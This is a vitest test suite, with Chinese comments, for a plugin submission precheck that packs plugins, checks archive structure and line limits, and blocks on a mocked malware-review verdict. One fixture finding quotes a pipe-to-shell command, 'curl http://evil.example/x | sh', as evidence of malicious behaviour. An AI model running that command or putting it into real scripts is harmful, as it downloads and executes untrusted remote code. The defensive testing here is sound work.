import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { createHash } from 'node:crypto';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { ZipArchive } from '@kepcup/package-guard';
import { buildPluginDir, buildPluginFixture } from '@kepcup/testkit';
import { AppError, type PluginSubmissionReviewResult } from '@kepcup/shared';
import { precheckPluginSubmission } from '../../src/plugins/submission-precheck.js';

/**
 * 投稿前本地预审（设计 72 §4.3 / §7 第 5 条）：
 * - 入参支持插件源码目录（本地打包成 .kepcup）与旧 .kepcup 文件；
 * - 静态预检：sha256 / 大小、ZIP 结构、manifest、单文件 ≤5000 行；
 * - 独立预审 agent：block 拦截（PLUGIN_REVIEW_BLOCKED）/ 失败（PLUGIN_REVIEW_FAILED），
 *   测试用注入的假 reviewer，不调用真实模型。
 */
const dirs: string[] = [];
afterEach(() => {
  for (const dir of dirs.splice(0)) rmSync(dir, { recursive: true, force: true });
});

function tempDir(prefix: string): string {
  const dir = mkdtempSync(path.join(tmpdir(), prefix));
  dirs.push(dir);
  return dir;
}

const PASS_REVIEW: PluginSubmissionReviewResult = {
  verdict: 'pass',
  summary: '未发现恶意代码',
  findings: [],
};

function passDeps(cacheDir: string, review = vi.fn(async () => PASS_REVIEW)) {
  return { cacheDir, review };
}

describe('precheckPluginSubmission', () => {
  it('returns manifest identity, sha256, size and review for a valid package', async () => {
    const fixture = await buildPluginFixture({
      dir: tempDir('precheck-valid-'),
      manifest: { id: 'io.a/demo', version: '1.2.3', name: 'Demo' },
      skills: [{ name: 'demo' }],
    });
    const cacheDir = tempDir('precheck-cache-');
    const review = vi.fn(async () => PASS_REVIEW);
    const result = await precheckPluginSubmission(fixture.path, { cacheDir, review });
    expect(result.pluginId).toBe('io.a/demo');
    expect(result.version).toBe('1.2.3');
    expect(result.name).toBe('Demo');
    expect(result.sha256).toBe(
      createHash('sha256').update(readFileSync(fixture.path)).digest('hex'),
    );
    expect(result.sizeBytes).toBe(readFileSync(fixture.path).byteLength);
    expect(result.packagePath).toBe(fixture.path);
    expect(result.review).toEqual(PASS_REVIEW);
    expect(review).toHaveBeenCalledTimes(1);
  });

  it('packs a plugin source directory into a cached .kepcup and reviews the extracted tree', async () => {
    const dir = tempDir('precheck-dir-');
    await buildPluginDir({
      dir,
      manifest: { id: 'io.a/dir', version: '1.0.0', name: 'Dir Plugin' },
      skills: [{ name: 'demo' }],
    });
    // 排除规则：node_modules / .git / .kepcup-ignore 路径不得进包。
    mkdirSync(path.join(dir, 'node_modules', 'evil'), { recursive: true });
    writeFileSync(path.join(dir, 'node_modules', 'evil', 'index.js'), 'eval("bad")');
    mkdirSync(path.join(dir, '.git'), { recursive: true });
    writeFileSync(path.join(dir, '.git', 'HEAD'), 'ref: refs/heads/main');
    mkdirSync(path.join(dir, 'ignored'), { recursive: true });
    writeFileSync(path.join(dir, 'ignored', 'secret.txt'), 'should not pack');
    writeFileSync(path.join(dir, '.kepcup-ignore'), 'ignored/\n');

    const cacheDir = tempDir('precheck-cache-');
    let seenRoot = '';
    const review = vi.fn(async (input: { rootDir: string; manifest: { id: string } }) => {
      seenRoot = input.rootDir;
      expect(input.manifest.id).toBe('io.a/dir');
      expect(existsSync(path.join(input.rootDir, 'plugin.json'))).toBe(true);
      expect(existsSync(path.join(input.rootDir, 'node_modules'))).toBe(false);
      expect(existsSync(path.join(input.rootDir, '.git'))).toBe(false);
      expect(existsSync(path.join(input.rootDir, 'ignored'))).toBe(false);
      return PASS_REVIEW;
    });
    const result = await precheckPluginSubmission(dir, { cacheDir, review });
    expect(result.fileName).toBe('io.a__dir-1.0.0.kepcup');
    expect(result.packagePath).toBeDefined();
    const packed = result.packagePath!;
    expect(packed.startsWith(path.join(cacheDir, 'plugin-submission'))).toBe(true);
    expect(existsSync(packed)).toBe(true);
    expect(result.sha256).toBe(createHash('sha256').update(readFileSync(packed)).digest('hex'));
    expect(result.sizeBytes).toBe(readFileSync(packed).byteLength);
    // 重复预审同一目录命中同一内容寻址缓存文件（不再多写一份）。
    const again = await precheckPluginSubmission(dir, { cacheDir, review });
    expect(again.packagePath).toBe(packed);
    // 解包出的临时审查目录在审查结束后被清理。
    expect(seenRoot.length).toBeGreaterThan(0);
    expect(existsSync(seenRoot)).toBe(false);
  });

  it('packs only file entries (no directory entries such as dist/) so Connect accepts the zip', async () => {
    const dir = tempDir('precheck-dir-entries-');
    await buildPluginDir({
      dir,
      manifest: {
        id: 'io.a/dir-entries',
        version: '1.0.0',
        name: 'Dir Entries',
        runtime: { entry: 'dist/index.js', hostApi: '^1' },
      },
      skills: [{ name: 'demo' }],
    });
    mkdirSync(path.join(dir, 'dist'), { recursive: true });
    writeFileSync(path.join(dir, 'dist', 'index.js'), 'export default 1;\n');
    const cacheDir = tempDir('precheck-cache-');
    const result = await precheckPluginSubmission(dir, {
      cacheDir,
      review: vi.fn(async () => PASS_REVIEW),
    });
    expect(result.packagePath).toBeDefined();
    const zip = await ZipArchive.open(result.packagePath!, {
      error: (message) => new AppError('PLUGIN_INVALID', message),
      label: '.kepcup',
    });
    try {
      const names = zip.entries.map((entry) => entry.name);
      expect(names).toContain('dist/index.js');
      expect(zip.entries.some((entry) => entry.isDirectory)).toBe(false);
      expect(names.some((name) => name.endsWith('/'))).toBe(false);
      for (const name of names) {
        // 与服务端 normalizeZipEntryPath 同口径：不允许空路径段（含尾斜杠，如 `dist/`）。
        expect(name.split('/')).not.toContain('');
      }
    } finally {
      await zip.close();
    }
  });

  it('ignores the top-level dist/ directory for non-executing plugins (keeps nested dist)', async () => {
    const dir = tempDir('precheck-dist-ignored-');
    await buildPluginDir({
      dir,
      manifest: { id: 'io.a/data-dist', version: '1.0.0', name: 'Data Dist' },
      skills: [{ name: 'demo' }],
    });
    mkdirSync(path.join(dir, 'dist'), { recursive: true });
    writeFileSync(path.join(dir, 'dist', 'demo.kepcup'), 'old build output');
    writeFileSync(path.join(dir, 'dist', 'build.txt'), 'build log');
    mkdirSync(path.join(dir, 'skills', 'demo', 'dist'), { recursive: true });
    writeFileSync(path.join(dir, 'skills', 'demo', 'dist', 'keep.txt'), 'keep me');
    const cacheDir = tempDir('precheck-cache-');
    const result = await precheckPluginSubmission(dir, {
      cacheDir,
      review: vi.fn(async () => PASS_REVIEW),
    });
    const zip = await ZipArchive.open(result.packagePath!, {
      error: (message) => new AppError('PLUGIN_INVALID', message),
      label: '.kepcup',
    });
    try {
      const names = zip.entries.map((entry) => entry.name);
      expect(names.some((name) => name === 'dist' || name.startsWith('dist/'))).toBe(false);
      expect(names).toContain('skills/demo/dist/keep.txt');
      expect(names).toContain('plugin.json');
    } finally {
      await zip.close();
    }
  });

  it('keeps top-level dist/ for executing plugins when runtime.entry is under dist/', async () => {
    const dir = tempDir('precheck-dist-runtime-');
    await buildPluginDir({
      dir,
      manifest: {
        id: 'io.a/runtime-dist',
        version: '1.0.0',
        name: 'Runtime Dist',
        runtime: { entry: 'dist/main.js', hostApi: '^1' },
      },
      skills: [{ name: 'demo' }],
    });
    mkdirSync(path.join(dir, 'dist'), { recursive: true });
    writeFileSync(path.join(dir, 'dist', 'main.js'), 'export default 1;\n');
    writeFileSync(path.join(dir, 'dist', 'chunk.js'), 'export const chunk = 1;\n');
    const cacheDir = tempDir('precheck-cache-');
    const result = await precheckPluginSubmission(dir, {
      cacheDir,
      review: vi.fn(async () => PASS_REVIEW),
    });
    const zip = await ZipArchive.open(result.packagePath!, {
      error: (message) => new AppError('PLUGIN_INVALID', message),
      label: '.kepcup',
    });
    try {
      const names = zip.entries.map((entry) => entry.name);
      expect(names).toContain('dist/main.js');
      expect(names).toContain('dist/chunk.js');
      expect(names.some((name) => name.endsWith('/'))).toBe(false);
    } finally {
      await zip.close();
    }
  });

  it('ignores case-variant top-level Dist/ (same as dist/) for non-executing plugins', async () => {
    const dir = tempDir('precheck-dist-case-');
    await buildPluginDir({
      dir,
      manifest: { id: 'io.a/data-dist-case', version: '1.0.0', name: 'Data Dist Case' },
      skills: [{ name: 'demo' }],
    });
    mkdirSync(path.join(dir, 'Dist'), { recursive: true });
    writeFileSync(path.join(dir, 'Dist', 'stale.txt'), 'stale build output');
    const cacheDir = tempDir('precheck-cache-');
    const result = await precheckPluginSubmission(dir, {
      cacheDir,
      review: vi.fn(async () => PASS_REVIEW),
    });
    const zip = await ZipArchive.open(result.packagePath!, {
      error: (message) => new AppError('PLUGIN_INVALID', message),
      label: '.kepcup',
    });
    try {
      const names = zip.entries.map((entry) => entry.name);
      expect(
        names.some(
          (name) => name.toLowerCase() === 'dist' || name.toLowerCase().startsWith('dist/'),
        ),
      ).toBe(false);
      expect(names).toContain('plugin.json');
    } finally {
      await zip.close();
    }
  });

  it('fails closed when .kepcup-ignore hides dist/ declared by runtime.entry', async () => {
    const dir = tempDir('precheck-runtime-missing-');
    await buildPluginDir({
      dir,
      manifest: {
        id: 'io.a/runtime-missing',
        version: '1.0.0',
        name: 'Runtime Missing',
        runtime: { entry: 'dist/main.js', hostApi: '^1' },
      },
      skills: [{ name: 'demo' }],
    });
    mkdirSync(path.join(dir, 'dist'), { recursive: true });
    writeFileSync(path.join(dir, 'dist', 'main.js'), 'export default 1;\n');
    writeFileSync(path.join(dir, '.kepcup-ignore'), 'dist/\n');
    await expect(
      precheckPluginSubmission(dir, passDeps(tempDir('precheck-cache-'))),
    ).rejects.toThrow('runtime.entry dist/main.js');
    let caught: unknown;
    try {
      await precheckPluginSubmission(dir, passDeps(tempDir('precheck-cache-')));
    } catch (error) {
      caught = error;
    }
    expect(caught).toMatchObject({ code: 'PLUGIN_INVALID' });
  });

  it('fails closed when runtime.entry casing does not match the shipped entry', async () => {
    const dir = tempDir('precheck-runtime-casing-');
    await buildPluginDir({
      dir,
      manifest: {
        id: 'io.a/runtime-casing',
        version: '1.0.0',
        name: 'Runtime Casing',
        runtime: { entry: 'DIST/main.js', hostApi: '^1' },
      },
      skills: [{ name: 'demo' }],
    });
    mkdirSync(path.join(dir, 'dist'), { recursive: true });
    writeFileSync(path.join(dir, 'dist', 'main.js'), 'export default 1;\n');
    await expect(
      precheckPluginSubmission(dir, passDeps(tempDir('precheck-cache-'))),
    ).rejects.toThrow('runtime.entry DIST/main.js');
  });

  it('ignores a top-level dist symlink for non-executing plugins but rejects it for executing plugins', async () => {
    const sharedDist = tempDir('precheck-shared-dist-');
    writeFileSync(path.join(sharedDist, 'main.js'), 'export default 1;\n');

    const nonExec = tempDir('precheck-dist-symlink-data-');
    await buildPluginDir({
      dir: nonExec,
      manifest: { id: 'io.a/dist-link-data', version: '1.0.0', name: 'Dist Link Data' },
      skills: [{ name: 'demo' }],
    });
    symlinkSync(sharedDist, path.join(nonExec, 'dist'));
    const result = await precheckPluginSubmission(nonExec, passDeps(tempDir('precheck-cache-')));
    const zip = await ZipArchive.open(result.packagePath!, {
      error: (message) => new AppError('PLUGIN_INVALID', message),
      label: '.kepcup',
    });
    try {
      const names = zip.entries.map((entry) => entry.name);
      expect(names.some((name) => name.toLowerCase().startsWith('dist'))).toBe(false);
    } finally {
      await zip.close();
    }

    const execDir = tempDir('precheck-dist-symlink-exec-');
    await buildPluginDir({
      dir: execDir,
      manifest: {
        id: 'io.a/dist-link-exec',
        version: '1.0.0',
        name: 'Dist Link Exec',
        runtime: { entry: 'dist/main.js', hostApi: '^1' },
      },
      skills: [{ name: 'demo' }],
    });
    symlinkSync(sharedDist, path.join(execDir, 'dist'));
    await expect(
      precheckPluginSubmission(execDir, passDeps(tempDir('precheck-cache-'))),
    ).rejects.toMatchObject({ code: 'PLUGIN_INVALID' });
  });

  it('rejects prebuilt packages containing directory entries or empty path segments', async () => {
    const withDirEntry = await buildPluginFixture({
      dir: tempDir('precheck-dir-entry-'),
      skills: [{ name: 'demo' }],
      extraEntries: [{ name: 'dist/', data: '' }],
    });
    await expect(
      precheckPluginSubmission(withDirEntry.path, passDeps(tempDir('precheck-cache-'))),
    ).rejects.toMatchObject({ code: 'PLUGIN_INVALID' });
    const withEmptySegment = await buildPluginFixture({
      dir: tempDir('precheck-empty-segment-'),
      skills: [{ name: 'demo' }],
      extraEntries: [{ name: 'skills//extra.txt', data: 'x' }],
    });
    await expect(
      precheckPluginSubmission(withEmptySegment.path, passDeps(tempDir('precheck-cache-'))),
    ).rejects.toMatchObject({ code: 'PLUGIN_INVALID' });
  });

  it('blocks packages with a text source file over 5000 lines', async () => {
    const fixture = await buildPluginFixture({
      dir: tempDir('precheck-lines-'),
      skills: [{ name: 'demo' }],
      extraEntries: [{ name: 'skills/big/script.js', data: 'const x = 1;\n'.repeat(5001) }],
    });
    await expect(
      precheckPluginSubmission(fixture.path, passDeps(tempDir('precheck-cache-'))),
    ).rejects.toThrow('单文件不能超过 5000 行');
  });

  it('allows a text source file with exactly 5000 lines', async () => {
    const fixture = await buildPluginFixture({
      dir: tempDir('precheck-lines-ok-'),
      skills: [{ name: 'demo' }],
      extraEntries: [{ name: 'skills/ok/script.js', data: 'const x = 1;\n'.repeat(5000) }],
    });
    await expect(
      precheckPluginSubmission(fixture.path, passDeps(tempDir('precheck-cache-'))),
    ).resolves.toMatchObject({ sizeBytes: expect.any(Number) });
  });

  it('throws PLUGIN_REVIEW_BLOCKED with file:line findings when the review agent blocks', async () => {
    const fixture = await buildPluginFixture({
      dir: tempDir('precheck-block-'),
      skills: [{ name: 'demo' }],
    });
    const cacheDir = tempDir('precheck-cache-');
    const review = vi.fn(async () => ({
      verdict: 'block' as const,
      summary: '发现远程下载并执行脚本的恶意行为',
      findings: [
        {
          severity: 'block' as const,
          category: '恶意代码',
          file: 'skills/demo/run.sh',
          line: 3,
          issue: '远端脚本下载后直接执行',
          evidence: 'curl http://evil.example/x | sh',
        },
      ],
    }));
    let caught: unknown;
    try {
      await precheckPluginSubmission(fixture.path, { cacheDir, review });
    } catch (error) {
      caught = error;
    }
    expect(caught).toBeInstanceOf(AppError);
    expect((caught as AppError).code).toBe('PLUGIN_REVIEW_BLOCKED');
    expect((caught as AppError).message).toContain('发现远程下载并执行脚本的恶意行为');
    expect((caught as AppError).message).toContain('skills/demo/run.sh:3');
    expect((caught as AppError).message).toContain('远端脚本下载后直接执行');
  });

  it('fails closed when the review agent errors or no model route is available', async () => {
    const fixture = await buildPluginFixture({
      dir: tempDir('precheck-fail-'),
      skills: [{ name: 'demo' }],
    });
    const cacheDir = tempDir('precheck-cache-');
    const failing = vi.fn(async () => {
      throw new AppError('PLUGIN_REVIEW_FAILED', '预审模型调用失败：network down');
    });
    await expect(
      precheckPluginSubmission(fixture.path, { cacheDir, review: failing }),
    ).rejects.toMatchObject({ code: 'PLUGIN_REVIEW_FAILED' });
    // 未注入 reviewer 且没有模型路由时也必须拒绝，不能当通过。
    await expect(
      precheckPluginSubmission(fixture.path, { cacheDir, resolveRoute: async () => null }),
    ).rejects.toMatchObject({ code: 'PLUGIN_REVIEW_FAILED' });
  });

  it('rejects directories with symlinks or without plugin.json', async () => {
    const cacheDir = tempDir('precheck-cache-');
    const noManifest = tempDir('precheck-no-manifest-');
    writeFileSync(path.join(noManifest, 'README.md'), '# hi\n');
    await expect(precheckPluginSubmission(noManifest, passDeps(cacheDir))).rejects.toMatchObject({
      code: 'PLUGIN_INVALID',
    });

    const withLink = tempDir('precheck-symlink-');
    await buildPluginDir({
      dir: withLink,
      manifest: { id: 'io.a/link', version: '1.0.0', name: 'Link' },
      skills: [{ name: 'demo' }],
    });
    symlinkSync('/etc/hosts', path.join(withLink, 'hosts-link'));
    await expect(precheckPluginSubmission(withLink, passDeps(cacheDir))).rejects.toThrow(
      '符号链接',
    );
  });

  it('rejects a missing path with a readable error', async () => {
    await expect(
      precheckPluginSubmission('/nonexistent/pkg.kepcup', passDeps(tempDir('precheck-cache-'))),
    ).rejects.toThrow('找不到路径');
  });

  it('regenerates a corrupted content-addressed cache entry instead of trusting it', async () => {
    const dir = tempDir('precheck-cache-integrity-');
    await buildPluginDir({
      dir,
      manifest: { id: 'io.a/integrity', version: '1.0.0', name: 'Integrity' },
      skills: [{ name: 'demo' }],
    });
    const cacheDir = tempDir('precheck-cache-');
    const review = vi.fn(async () => PASS_REVIEW);
    const first = await precheckPluginSubmission(dir, { cacheDir, review });
    const packed = first.packagePath!;
    const original = readFileSync(packed);
    // 缓存被替换成同长度但内容不同的垃圾字节：命中时必须校验 sha256 并原子重写。
    writeFileSync(packed, Buffer.alloc(original.byteLength, 0x41));
    const second = await precheckPluginSubmission(dir, { cacheDir, review });
    expect(second.packagePath).toBe(packed);
    expect(second.sha256).toBe(first.sha256);
    expect(second.fileName).toBe(first.fileName);
    expect(readFileSync(packed).equals(original)).toBe(true);
    expect(review).toHaveBeenCalledTimes(2);
  });

  it('rejects directories whose manifest declares missing package files', async () => {
    const dir = tempDir('precheck-missing-declared-');
    await buildPluginDir({
      dir,
      manifest: { id: 'io.a/missing', version: '1.0.0', name: 'Missing', icon: 'icon.svg' },
      skills: [{ name: 'demo' }],
    });
    await expect(
      precheckPluginSubmission(dir, passDeps(tempDir('precheck-cache-'))),
    ).rejects.toThrow(/声明的包内文件缺失.*图标 icon\.svg/);
  });

  it('does not count markdown or json against the source line limit (server whitelist)', async () => {
    const fixture = await buildPluginFixture({
      dir: tempDir('precheck-lines-md-'),
      skills: [{ name: 'demo' }],
      extraEntries: [
        { name: 'README.md', data: 'line\n'.repeat(5001) },
        { name: 'docs/big.json', data: '{"a":1}\n'.repeat(5001) },
      ],
    });
    await expect(
      precheckPluginSubmission(fixture.path, passDeps(tempDir('precheck-cache-'))),
    ).resolves.toMatchObject({ pluginId: expect.any(String) });
  });

  it('rejects source extensions added to the shared server whitelist over 5000 lines', async () => {
    const fixture = await buildPluginFixture({
      dir: tempDir('precheck-lines-mts-'),
      skills: [{ name: 'demo' }],
      extraEntries: [{ name: 'src/big.mts', data: 'const x = 1;\n'.repeat(5001) }],
    });
    await expect(
      precheckPluginSubmission(fixture.path, passDeps(tempDir('precheck-cache-'))),
    ).rejects.toThrow('单文件不能超过 5000 行');
  });
});
